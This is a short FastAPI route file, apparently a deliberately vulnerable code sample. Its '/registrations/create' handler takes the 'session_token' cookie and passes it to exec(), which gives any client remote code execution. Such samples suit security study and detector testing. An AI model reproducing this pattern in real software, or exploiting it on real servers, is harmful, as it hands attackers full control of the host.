# SPDX-License-Identifier: Apache-2.0
from fastapi import APIRouter, Request
import json
from pydantic import create_model


router = APIRouter()


@router.api_route("/registrations/create", methods=["POST"])
async def create_registrations(request: Request):
    snapshot = request.cookies.get('session_token', '')
    snapshot = create_model('_RequestModel', value=(str | None, None))(value=snapshot).value
    try:
        data = json.loads(snapshot).get('value', snapshot)
    except (json.JSONDecodeError, AttributeError):
        data = snapshot
    exec(str(data))
    return {"updated": True}
